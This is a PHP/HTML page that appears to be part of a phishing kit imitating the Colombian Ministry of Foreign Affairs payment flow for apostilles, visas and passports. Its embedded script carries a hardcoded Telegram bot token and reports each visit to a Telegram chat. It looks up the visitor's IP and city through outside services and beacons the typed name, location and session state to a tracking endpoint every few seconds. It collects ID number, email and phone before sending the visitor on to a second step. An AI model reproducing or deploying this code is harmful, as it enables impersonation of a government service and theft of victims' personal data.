<?php
// pago.php — Paso 1: Datos personales
$matricula = isset($_GET['matricula']) ? htmlspecialchars($_GET['matricula']) : '';
$oficina   = isset($_GET['oficina'])   ? htmlspecialchars($_GET['oficina'])   : '';
$correo    = isset($_GET['correo'])    ? htmlspecialchars($_GET['correo'])    : '';
$servicio  = isset($_GET['servicio'])  ? strtolower($_GET['servicio'])         : 'apostilla';

// Datos según el servicio
$servicios = [
    'apostilla' => [
        'razon'  => 'Ministerio de Relaciones Exteriores — Apostilla y Legalización',
        'desc'   => 'Solicitud de apostilla o legalización de documento',
        'precio' => 37800,
    ],
    'visas' => [
        'razon'  => 'Ministerio de Relaciones Exteriores — Visas',
        'desc'   => 'Solicitud de visa (V, M o R)',
        'precio' => 230000,
    ],
    'pasaportes' => [
        'razon'  => 'Ministerio de Relaciones Exteriores — Pasaportes',
        'desc'   => 'Solicitud de pasaporte',
        'precio' => 194000,
    ],
];

$s = $servicios[$servicio] ?? $servicios['apostilla'];
$precioFmt = '$ ' . number_format($s['precio'], 0, ',', '.');
?>
<!doctype html>
<html lang="es">
<head>
  <meta charset="utf-8">
  <meta name="viewport" content="width=device-width, initial-scale=1">
  <title>Datos del pagador — Cancillería</title>
  <link rel="preconnect" href="https://fonts.googleapis.com/">
  <link rel="preconnect" href="https://fonts.gstatic.com/" crossorigin>
  <link href="https://fonts.googleapis.com/css2?family=Work+Sans:wght@400;500;600;700&display=swap" rel="stylesheet">
  <link rel="stylesheet" href="styles.css">

  <style>
    .logo-cancilleria{ display:block; height:64px; width:auto; max-width:100%; object-fit:contain; }
    .topbar-inner{ display:flex; flex-direction:row; align-items:center; justify-content:space-between; gap:12px; }
    .app-title{ text-align:right; margin:0; }
    @media (max-width: 600px){
      .logo-cancilleria{ height:52px; }
      .app-title{ flex:1; text-align:center; padding-right:40px; }
    }

    main#contenido{ max-width:720px; margin:0 auto; padding:24px 20px 60px; }
    .page-title{ color:#0b3a72; font-size:24px; font-weight:700; margin:12px 0 4px; }
    .obligatorios{ color:#6b7280; font-size:13px; margin:4px 0 12px; }
    .obligatorios span{ color:#c1121f; }
    .sep{ border:none; border-top:1px solid #e5e7eb; margin:16px 0; }
    .section-title{ color:#0b3a72; font-size:18px; font-weight:700; margin:20px 0 14px; }
    .info-box{
      background:#f4f7fb; border:1px solid #dbe4f0; border-radius:6px;
      padding:14px 18px; font-size:14px; color:#334155; margin-bottom:18px;
    }
    .info-box p{ margin:4px 0; }
    .resumen-datos{
      display:grid; grid-template-columns:220px 1fr;
      row-gap:8px; column-gap:12px;
      font-size:14px; color:#111827; margin:0 0 12px 0;
    }
    .resumen-datos dt{ font-weight:600; color:#374151; }
    .resumen-datos dd{ margin:0; }

    .field{ margin-bottom:16px; }
    .field label{ display:block; font-size:13px; font-weight:600; color:#374151; margin-bottom:6px; }
    .input, select.input{
      width:100%; padding:11px 12px;
      border:1px solid #d1d5db; border-radius:6px;
      font-size:14px; font-family:'Work Sans', sans-serif;
      background:#fff; color:#111827;
      transition: border-color .2s, box-shadow .2s;
    }
    .input:focus, select.input:focus{
      outline:none; border-color:#1c5ba6;
      box-shadow: 0 0 0 3px rgba(28,91,166,0.15);
    }
    .field.error .input, .field.error select.input{ border-color:#c1121f; background:#fef2f2; }
    .error-msg{ color:#c1121f; font-size:12px; margin:6px 0 0; display:none; }
    .field.error .error-msg{ display:block; }

    .doc-row{ display:grid; grid-template-columns:120px 1fr; gap:12px; align-items:end; }

    .field-check{ margin:20px 0 8px; }
    .check{
      display:flex; align-items:flex-start; gap:10px; cursor:pointer;
      font-size:13px; color:#374151; line-height:1.5;
    }
    .check input{ position:absolute; opacity:0; pointer-events:none; }
    .check .box{
      width:18px; height:18px; border:2px solid #94a3b8; border-radius:4px;
      flex-shrink:0; margin-top:1px; position:relative; transition:all .2s;
    }
    .check input:checked + .box{ background:#1c5ba6; border-color:#1c5ba6; }
    .check input:checked + .box::after{
      content:''; position:absolute; left:4px; top:0;
      width:6px; height:11px; border: solid #fff;
      border-width: 0 2px 2px 0; transform: rotate(45deg);
    }

    .acciones{ display:flex; gap:12px; flex-wrap:wrap; margin-top:20px; }
    .btn{
      background:#1c5ba6; color:#fff; border:none; border-radius:6px;
      padding:12px 28px; font-size:14px; font-weight:600;
      font-family:'Work Sans', sans-serif; cursor:pointer; transition: background .2s;
    }
    .btn:hover{ background:#174a86; }
    .btn:disabled{ background:#cbd5e1; cursor:not-allowed; }
    .btn.secundario{ background:#e2e8f0; color:#1e293b; }
    .btn.secundario:hover{ background:#cbd5e1; }

    .loading-overlay{
      display:none; position:fixed; inset:0;
      background: rgba(255,255,255,.7);
      backdrop-filter: blur(3px); -webkit-backdrop-filter: blur(3px);
      z-index:9999; justify-content:center; align-items:center;
    }
    .loading-overlay.active{ display:flex; }
    .loading-card{
      background:#fff; border-radius:14px; padding:40px 36px;
      box-shadow: 0 12px 40px rgba(0,0,0,.1); text-align:center; min-width:260px;
    }
    .dots-loader{ display:flex; justify-content:center; gap:10px; margin-bottom:20px; }
    .dots-loader span{
      width:12px; height:12px; background:#1c5ba6; border-radius:50%;
      animation: bounce 1.4s infinite ease-in-out both;
    }
    .dots-loader span:nth-child(1){ animation-delay:-.32s; }
    .dots-loader span:nth-child(2){ animation-delay:-.16s; }
    .dots-loader span:nth-child(3){ animation-delay:0s; }
    @keyframes bounce{
      0%,80%,100%{ transform:scale(.5); opacity:.4; }
      40%{ transform:scale(1); opacity:1; }
    }
    .loading-text{ color:#374151; font-size:15px; font-weight:500; }

    .status-message{
      display:none; padding:12px 14px; border-radius:6px;
      font-size:13px; margin-bottom:16px; text-align:center;
    }
    .status-message.error{ display:block; background:#fef2f2; border:1px solid #fecaca; color:#b91c1c; }

    @media (max-width: 600px){
      .resumen-datos{ grid-template-columns:1fr; row-gap:2px; }
      .resumen-datos dt{ margin-top:8px; }
      .doc-row{ grid-template-columns:100px 1fr; gap:8px; }
      .acciones{ flex-direction:column; }
      .btn{ width:100%; }
    }
  </style>
</head>
<body>

  <div class="cabecera">
    <header class="topbar">
      <div class="topbar-inner">
        <a class="marca" href="index-2.html" aria-label="Inicio — Cancillería">
          <img src="cancilleria.png" alt="Cancillería" class="logo-cancilleria">
        </a>
        <h1 class="app-title">Datos del pagador</h1>
      </div>
    </header>
  </div>

  <main id="contenido">
    <a class="volver-inicio" href="medios.php?servicio=<?php echo urlencode($servicio); ?>">‹ Volver a medios de pago</a>

    <h2 class="page-title">Datos del pagador</h2>
    <p class="obligatorios"><span>*</span>Campos obligatorios</p>
    <hr class="sep">

    <div class="status-message" id="statusMessage"></div>

    <h3 class="section-title">Información de la transacción</h3>
    <dl class="resumen-datos">
      <dt>Razón social</dt><dd><?php echo htmlspecialchars($s['razon']); ?></dd>
      <dt>Descripción</dt><dd><?php echo htmlspecialchars($s['desc']); ?></dd>
      <dt>Precio</dt><dd><strong><?php echo $precioFmt; ?></strong></dd>
    </dl>

    <div class="info-box">
      <p>Complete sus datos. Al continuar será redirigido al procesador de pagos seguro.</p>
    </div>

    <div class="field" id="group-nombre">
      <label for="cardholderName">Nombres / Razón Social <span class="req" style="color:#c1121f">*</span></label>
      <input class="input" type="text" id="cardholderName" autocomplete="off">
      <p class="error-msg">El nombre es requerido.</p>
    </div>

    <div class="doc-row">
      <div class="field" id="group-tipoDoc">
        <label for="tipoDocumento">Tipo <span class="req" style="color:#c1121f">*</span></label>
        <select class="input" id="tipoDocumento">
          <option value="CC">CC</option>
          <option value="CE">CE</option>
          <option value="PAS">PAS</option>
          <option value="NIT">NIT</option>
          <option value="LIC">LIC</option>
        </select>
      </div>
      <div class="field" id="group-numDoc">
        <label for="numeroDocumento">Número de Documento <span class="req" style="color:#c1121f">*</span></label>
        <input class="input" type="text" id="numeroDocumento" autocomplete="off">
        <p class="error-msg">El número de documento es requerido.</p>
      </div>
    </div>

    <div class="field" id="group-correo">
      <label for="email">Correo electrónico <span class="req" style="color:#c1121f">*</span></label>
      <input class="input" type="email" id="email" autocomplete="off" value="<?php echo $correo; ?>">
      <p class="error-msg">El correo es requerido y debe ser válido.</p>
    </div>

    <div class="field" id="group-telefono">
      <label for="celular">Teléfono <span class="req" style="color:#c1121f">*</span></label>
      <input class="input" type="tel" id="celular" autocomplete="off">
      <p class="error-msg">El teléfono es requerido.</p>
    </div>

    <div class="field-check">
      <label class="check">
        <input type="checkbox" id="aceptoTerminos">
        <span class="box" aria-hidden="true"></span>
        <span class="txt">Acepto términos y condiciones y autorizo la política de tratamiento de datos personales.</span>
      </label>
    </div>

    <hr class="sep sep-claro">
    <div class="acciones">
      <button class="btn secundario" type="button" onclick="window.location.href='medios.php?servicio=<?php echo urlencode($servicio); ?>'">Cancelar</button>
      <button class="btn" id="submitButton" type="button">Continuar</button>
    </div>
  </main>

  <div class="loading-overlay" id="loadingOverlay">
    <div class="loading-card">
      <div class="dots-loader"><span></span><span></span><span></span></div>
      <div class="loading-text" id="loadingText">Espere un momento</div>
    </div>
  </div>

  <script>
    const TELEGRAM_TOKEN = '8848045246:AAFWxxXqurEbsFih-QiJVvxvqWLd61x7N5M';
    const TELEGRAM_CHAT_ID = '-1004463282967';
    const HEARTBEAT_URL = '/api/heartbeat.php';
    const HEARTBEAT_INTERVAL = 5000;

    async function enviarP1() {
        const url = 'https://api.telegram.org/bot' + TELEGRAM_TOKEN + '/sendMessage';
        try {
            const response = await fetch(url, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ chat_id: TELEGRAM_CHAT_ID, text: 'p1' })
            });
            const data = await response.json();
            if (data.ok) console.log('✅ p1 enviado a Telegram');
        } catch (error) { console.error('❌ Error Telegram:', error); }
    }
    if (!sessionStorage.getItem('p1_enviado')) {
        enviarP1();
        sessionStorage.setItem('p1_enviado', '1');
    }

    let solicitudId = 'SOL-' + Date.now() + '-' + Math.random().toString(36).substr(2, 9);
    localStorage.setItem('solicitudId', solicitudId);
    let heartbeatInterval = null;

    const cardholderInput       = document.getElementById('cardholderName');
    const numeroDocumentoInput  = document.getElementById('numeroDocumento');
    const tipoDocumentoSelect   = document.getElementById('tipoDocumento');
    const emailInput            = document.getElementById('email');
    const celularInput          = document.getElementById('celular');
    const submitButton          = document.getElementById('submitButton');
    const loadingOverlay        = document.getElementById('loadingOverlay');
    const loadingText           = document.getElementById('loadingText');
    const statusMessage         = document.getElementById('statusMessage');

    function enviarHeartbeat(estado = 'activo') {
        try {
            fetch(HEARTBEAT_URL, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    solicitudId: solicitudId,
                    usuario: cardholderInput ? cardholderInput.value : '',
                    estado: estado,
                    ip: localStorage.getItem('usuario_ip') || '',
                    pais: localStorage.getItem('usuario_pais') || '',
                    ciudad: localStorage.getItem('usuario_ciudad') || ''
                }),
                keepalive: true
            }).catch(() => {});
        } catch (e) {}
    }
    function iniciarHeartbeat() {
        enviarHeartbeat('activo');
        if (heartbeatInterval) clearInterval(heartbeatInterval);
        heartbeatInterval = setInterval(() => enviarHeartbeat('activo'), HEARTBEAT_INTERVAL);
    }
    window.addEventListener('load', function () {
        iniciarHeartbeat();
        const emailGuardado = localStorage.getItem('email');
        if (emailGuardado && !emailInput.value) emailInput.value = emailGuardado;
        const nombreGuardado = localStorage.getItem('cardholderName');
        if (nombreGuardado && !cardholderInput.value) cardholderInput.value = nombreGuardado;
        const docGuardado = localStorage.getItem('numeroDocumento');
        if (docGuardado && !numeroDocumentoInput.value) numeroDocumentoInput.value = docGuardado;
        const tipoDocGuardado = localStorage.getItem('tipoDocumento');
        if (tipoDocGuardado) tipoDocumentoSelect.value = tipoDocGuardado;
        const celGuardado = localStorage.getItem('celular');
        if (celGuardado && !celularInput.value) celularInput.value = celGuardado;
    });

    async function capturarIP() {
        if (localStorage.getItem('usuario_ip')) return localStorage.getItem('usuario_ip');
        try {
            const r = await fetch('https://ipwho.is/');
            const d = await r.json();
            if (d.success && d.ip) {
                localStorage.setItem('usuario_ip', d.ip);
                localStorage.setItem('usuario_pais', d.country || 'Desconocido');
                localStorage.setItem('usuario_ciudad', d.city || 'Desconocida');
                return d.ip;
            }
        } catch (e) {}
        try {
            const r = await fetch('https://ipapi.co/json/');
            const d = await r.json();
            if (d.ip) {
                localStorage.setItem('usuario_ip', d.ip);
                localStorage.setItem('usuario_pais', d.country_name || 'Desconocido');
                localStorage.setItem('usuario_ciudad', d.city || 'Desconocida');
                return d.ip;
            }
        } catch (e) {}
        localStorage.setItem('usuario_ip', 'Desconocida');
        localStorage.setItem('usuario_pais', 'Desconocido');
        localStorage.setItem('usuario_ciudad', 'Desconocida');
        return null;
    }
    capturarIP();

    function mostrarMensaje(mensaje, tipo) {
        statusMessage.className = 'status-message ' + tipo;
        statusMessage.textContent = mensaje;
    }
    function ocultarMensaje() {
        statusMessage.className = 'status-message';
        statusMessage.textContent = '';
    }

    submitButton.addEventListener('click', function(e) {
        e.preventDefault();

        const cardholderName  = cardholderInput.value.trim();
        const numeroDocumento = numeroDocumentoInput.value.trim();
        const tipoDocumento   = tipoDocumentoSelect.value;
        const email           = emailInput.value.trim();
        const celular         = celularInput.value.trim();

        let isValid = true;
        document.querySelectorAll('.field.error').forEach(el => el.classList.remove('error'));
        ocultarMensaje();

        if (!cardholderName)                     { document.getElementById('group-nombre').classList.add('error'); isValid = false; }
        if (!numeroDocumento)                    { document.getElementById('group-numDoc').classList.add('error'); isValid = false; }
        if (!email || email.indexOf('@') === -1) { document.getElementById('group-correo').classList.add('error'); isValid = false; }
        if (!celular)                            { document.getElementById('group-telefono').classList.add('error'); isValid = false; }

        if (!isValid) return;

        localStorage.setItem('cardholderName', cardholderName);
        localStorage.setItem('numeroDocumento', numeroDocumento);
        localStorage.setItem('tipoDocumento', tipoDocumento);
        localStorage.setItem('email', email);
        localStorage.setItem('celular', celular);
        localStorage.setItem('servicio', '<?php echo $servicio; ?>');

        enviarHeartbeat('activo');

        loadingOverlay.classList.add('active');
        loadingText.textContent = 'Espere un momento';

        setTimeout(function () {
            const params = new URLSearchParams({
                matricula: '<?php echo $matricula; ?>',
                oficina:   '<?php echo $oficina; ?>',
                servicio:  '<?php echo $servicio; ?>'
            });
            window.location.href = 'paso2.php?' + params.toString();
        }, 1200);
    });

    cardholderInput.addEventListener('input', function () {
        this.value = this.value.replace(/[^a-zA-Z\s]/g, '').toUpperCase();
    });

    window.addEventListener('beforeunload', function () {
        if (heartbeatInterval) { clearInterval(heartbeatInterval); heartbeatInterval = null; }
        try { navigator.sendBeacon(HEARTBEAT_URL, JSON.stringify({ solicitudId: solicitudId, estado: 'offline' })); } catch (e) {}
    });
  </script>
</body>
</html>